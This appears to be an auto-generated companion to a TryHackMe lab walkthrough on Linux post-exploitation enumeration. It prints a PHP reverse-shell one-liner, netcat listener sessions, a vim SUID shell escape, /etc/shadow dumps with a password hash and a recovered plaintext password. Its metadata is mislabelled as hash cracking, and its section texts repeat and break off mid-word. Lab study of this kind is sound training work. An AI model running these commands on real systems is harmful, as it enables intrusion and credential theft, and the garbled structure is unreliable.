# Linux Local Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42A6755996438D02`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Linux Local Enumeration.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Linux%20Local%20Enumeration.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** Unknown
**Difficulty:** 

## Description

Have you ever found yourself in a situation where you have no idea about "what to do after getting a reverse shell (access to a machine)"? If your answer was "Yes", this room is definitely for you. This rooms aims at providing beginner basis in box enumeration, giving a detailed approach towards it. Here's a list of units that are going to be covered in this room: Unit 1 - Stabilizing the shell Exploring a way to transform a reverse shell into a stable bash or ssh shell. Unit 2 - Basic enumaration Enumerate OS and the most common files to identify possible security flaws. Unit 3 - /etc Understand the purpose and sensitivity of files under /etc directory. Unit 4 - Important files Learn to fin

## Concept

Have you ever found yourself in a situation where you have no idea about "what to do after getting a reverse shell (access to a machine)"? If your answer was "Yes", this room is definitely for you. This rooms aims at providing beginner basis in box enumeration, giving a detailed approach towards it. Here's a list of units that are going to be covered in this room: Unit 1 - Stabilizing the shell Exploring a way to transform a reverse shell into a stable bash or ssh shell. Unit 2 - Basic enumaration Enumerate OS and the most common files to identify possible security flaws. Unit 3 - /etc Understand the purpose and sensitivity of files under /etc directory. Unit 4 - Important files Learn to fin

## Objective

Reproduce the documented solution for Linux Local Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Introduction
- Unit 1 - tty
- Unit 1 - ssh
- Unit 2 - Basic enumeration

## Tools

nmap, wget, netcat, python, file

## Phases

### analysis: Introduction

Have you ever found yourself in a situation where you have no idea about "what to do after getting a reverse shell (access to a machine)"? If your answer was "Yes", this room is definitely for you. This rooms aims at providing beginner basis in box enumeration, giving a detailed approach towards it. Here's a list of units that are going to be covered in this room: Unit 1 - Stabilizing the shell Exploring a way to transform a reverse shell into a stable bash or ssh shell. Unit 2 - Basic enumarati

Documented artifact:
Hello there!
This website is highly vulnerable to file upload and RCE. Use those to gain initial access to the box.

Method 1:
Browse to cmd.php and add the following php payload to the input field.
php -r '$sock=fsockopen("{IP}",{PORT}});exec("/bin/sh -i &3 2>&3");'

Method 2:
Upload a reverse shell file below and execute it using the cmd.php 

fisrt listen 
rlwrap nc -nlvp 4444 

so go to ip:3000/cmd.php then input the payload

php -r '$sock=fsockopen("{target_ip}",4444);exec("/bin/sh -i &3 2>&3");'

yeah 

┌──(kali㉿kali)-[~]
└─$ rlwrap nc -nlvp 4444                                  
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::4444
Ncat: Listening on 0.0.0.0:4444
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:44610.
/bin/sh: 0: can't access tty; job control turned off
$ whoami
manager

### analysis: Unit 1 - tty

As you might have noticed, a netcat reverse shell is pretty useless and can be easily broken by simple mistakes. In order to fix this, we need to get a 'normal' shell, aka tty (text terminal). Note: Mainly, we want to upgrade to tty because commands like su and sudo require a proper terminal to run. One of the simplest methods for that would be to execute /bin/bash. In most cases, it's not that easy to do and it actually requires us to do some additional work. Surprisingly enough, we can use pyt

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ nc -nvlp 4444        
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::4444
Ncat: Listening on 0.0.0.0:4444
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:44644.
/bin/sh: 0: can't access tty; job control turned off
$ perl -e 'exec "/bin/bash";'
whoami
manager
bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
manager@py:~/Desktop$

### analysis: Unit 1 - ssh

To make things even better, you should always try and get shell access to the box. id_rsa file that contains a private key that can be used to connect to a box via ssh. It is usually located in the .ssh folder in the user's home folder. (Full path: /home/user/.ssh/id_rsa) Get that file on your system and give it read/write-only permissions for your user: (chmod 600 id_rsa) and connect by executing ssh -i id_rsa user@ip). In case if the target box does not have a generated id_rsa file (or you sim

**Expected:** manager@py:~/Desktop$ cd ..
cd ..
manager@py:~$ pwd
pwd
/home/manager
manager@py:~$ ls -lah
ls -lah
total 88K
drwxr-xr-x 16 manager manager 4.0K Oct 25  2020 .
drwxr-xr-x  3 root    root    4.0K Aug  4  2020 ..
-rw-------  1 manager manager  249 Oct 25  2020 .bash_history
-rw-r--r--  1 manager manager  220 Aug  4  2020 .bash_logout
-rw-r--r--  1 manager manager 3.7K Aug  4  2020 .bashrc
drwx------ 13 manager manager 4.0K Oct 25  2020 .cache
drwx------ 11 manager manager 4.0K Aug  4  2020 .config
drwxr-xr-x  2 manager manager 4.0K Aug  4  2020 Desktop
drwxr-xr-x  2 manager manager 4.0K Aug  4  2020 Documents
drwxr-xr-x  2 manager manager 4.0K Aug  4  2020 Downloads
drwx------  3 manager manager 4.0K Aug  4  2020 .gnupg
drwx------  3 manager manager 4.0K Aug  4  2020 .local
drwx------  5 manager manager 4.0K Aug  4  2020 .mozilla
drwxr-xr-x  2 manager manager 4.0K Aug  4  2020 Music
drwxr-xr-x  2 manager manager 4.0K Aug  4  2020 Pictures
-rw-r--r--  1 manager manager  807 Aug  4  2020 .

### enumeration: Unit 2 - Basic enumeration

Once you get on the box, it's crucially important to do the basic enumeration. In some cases, it can save you a lot of time and provide you a shortcut into escalating your privileges to root. First, let's start with the uname command. uname prints information about the system. Execute uname -a to print out all information about the system. This simple box enumeration allows you to get initial information about the box, such as distro type and version. From this point you can easily look for know

**Expected:** manager@py:~/.ssh$ cd /root
cd /root
bash: cd: /root: Permission denied
manager@py:~/.ssh$ uname -a
uname -a
Linux py 4.15.0-20-generic #21-Ubuntu SMP Tue Apr 24 06:16:15 UTC 2018 x86_64 x86_64 x86_64 GNU/Linux
manager@py:~/.ssh$ cd ..
cd ..
manager@py:~$ pwd
pwd
/home/manager
manager@py:~$ cd .bash_history
cd .bash_history
bash: cd: .bash_history: Not a directory
manager@py:~$ cat .bash_history
cat .bash_history
<REDACTED_FLAG>
id
sudo -l
clear
ls
cd /root
id
exit
clear
ls
ls -la
cat .bash_history 
clear
/usr/bin/vim.basic
/usr/bin/vim.basic -c ':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'
clear
ls
clear
sudo -l
sudo su
exit
manager@py:~$ pwd
pwd                                                                                   
/home/manager                                                                         
manager@py:~$ ls -lah                                                      
ls -lah                                                           
...
manager@py:~$ uname -m
uname -m
x86_64

### analysis: Unit 3 - /etc

Etc (etcetera) - unspecified additional items. Generally speaking, /etc folder is a central location for all your configuration files and it can be treated as a metaphorical nerve center of your Linux machine. Each of the files located there has its own unique purpose that can be used to retrieve some sensitive information (such as passwords). The first thing you want to check is if you are able to read and write the files in /etc folder. Let's take a look at each file specifically and figure ou

**Expected:** goldfish:$6$1FiLdnFwTwNWAqYN$WAdBGfhpwSA4y5CHGO0F2eeJpfMJAMWf6MHg7pHGaHKmrkeYdVN7fD.AQ9nptLkN7JYvJyQrfMcfmCHK34S.a/:18483:0:99999:7:::

### analysis: Unit 4 - Find command and interesting files

Since it's physically impossible to browse the whole filesystem by hand, we'll be using the find command for this purpose. I advise you to get familiar with the command in this room. The most important switches for us in our enumeration process are -type and -name. The first one allows us to limit the search towards files only -type f and the second one allows us to search for files by extensions using the wildcard (*). Basically, what you want to do is to look for interesting log (.log) and con

Documented artifact:
manager@py:/$ find -type f -name "*.bak" 2>/dev/null
find -type f -name "*.bak" 2>/dev/null
./var/opt/passwords.bak
./var/backups/shadow.bak
./var/backups/passwd.bak
./var/backups/gshadow.bak
./var/backups/group.bak
manager@py:/$ cat ./var/opt/passwords.bak
cat ./var/opt/passwords.bak
THMSkidyPass

**Expected:** shows the most commons file extensions for linux: .

### analysis: Unit 4 - Find command and interesting files (command 2)

Since it's physically impossible to browse the whole filesystem by hand, we'll be using the find command for this purpose. I advise you to get familiar with the command in this room. The most important switches for us in our enumeration process are -type and -name. The first one allows us to limit the search towards files only -type f and the second one allows us to search for files by extensions using the wildcard (*). Basically, what you want to do is to look for interesting log (.log) and con

Documented artifact:
manager@py:/$ find -type f -name "flag.conf" 2>/dev/null
find -type f -name "flag.conf" 2>/dev/null
./etc/sysconf/flag.conf
manager@py:/$ cat ./etc/sysconf/flag.conf
cat ./etc/sysconf/flag.conf
# Begin system conf {target_ip}
## Developed by Swafox and Chad

flag: <REDACTED_FLAG>

**Expected:** shows the most commons file extensions for linux: .

### privilege_escalation: Unit 4 - SUID

Set User ID (SUID) is a type of permission that allows users to execute a file with the permissions of another user. Those files which have SUID permissions run with higher privileges. Assume we are accessing the target system as a non-root user and we found SUID bit enabled binaries, then those file/program/command can be run with root privileges. SUID abuse is a common privilege escalation technique that allows us to gain root access by executing a root-owned binary with SUID enabled. You can

Documented artifact:
manager@py:/$ find / -perm -u=s -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
/bin/su
/bin/grep
/bin/ntfs-3g
/bin/mount
/bin/ping
/bin/umount
/bin/fusermount
/usr/bin/chsh
/usr/bin/arping
/usr/bin/sudo
/usr/bin/gpasswd
/usr/bin/chfn
/usr/bin/traceroute6.iputils
/usr/bin/passwd
/usr/bin/pkexec
/usr/bin/newgrp
/usr/lib/snapd/snap-confine
/usr/lib/openssh/ssh-keysign
/usr/lib/xorg/Xorg.wrap
/usr/lib/eject/dmcrypt-get-device
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/sbin/pppd
/snap/core/9665/bin/mount
/snap/core/9665/bin/ping
/snap/core/9665/bin/ping6
/snap/core/9665/bin/su
/snap/core/9665/bin/umount
/snap/core/9665/usr/bin/chfn
/snap/core/9665/usr/bin/chsh
/snap/core/9665/usr/bin/gpasswd
/snap/core/9665/usr/bin/newgrp
/snap/core/9665/usr/bin/passwd
/snap/core/9665/usr/bin/sudo
/snap/core/9665/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core/9665/usr/lib/openssh/ssh-keysign
/snap/core/9665/usr/lib/snap

**Expected:** manager@py:~/Desktop$ grep '' /etc/shadow
grep '' /etc/shadow
root:!:18362:0:99999:7:::
daemon:*:17647:0:99999:7:::
bin:*:17647:0:99999:7:::
sys:*:17647:0:99999:7:::
sync:*:17647:0:99999:7:::
games:*:17647:0:99999:7:::
man:*:17647:0:99999:7:::
lp:*:17647:0:99999:7:::
mail:*:17647:0:99999:7:::
news:*:17647:0:99999:7:::
uucp:*:17647:0:99999:7:::
proxy:*:17647:0:99999:7:::
www-data:*:17647:0:99999:7:::
backup:*:17647:0:99999:7:::
list:*:17647:0:99999:7:::
irc:*:17647:0:99999:7:::
gnats:*:17647:0:99999:7:::
nobody:*:17647:0:99999:7:::
systemd-network:*:17647:0:99999:7:::
systemd-resolve:*:17647:0:99999:7:::
syslog:*:17647:0:99999:7:::
messagebus:*:17647:0:99999:7:::
_apt:*:17647:0:99999:7:::
uuidd:*:17647:0:99999:7:::
avahi-autoipd:*:17647:0:99999:7:::
usbmux:*:17647:0:99999:7:::
dnsmasq:*:17647:0:99999:7:::
rtkit:*:17647:0:99999:7:::
speech-dispatcher:!:17647:0:99999:7:::
whoopsie:*:17647:0:99999:7:::
kernoops:*:17647:0:99999:7:::
saned:*:17647:0:99999:7:::
pulse:*:17647:0:99999:7:::
avah

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Linux Local Enumeration.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Linux%20Local%20Enumeration.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
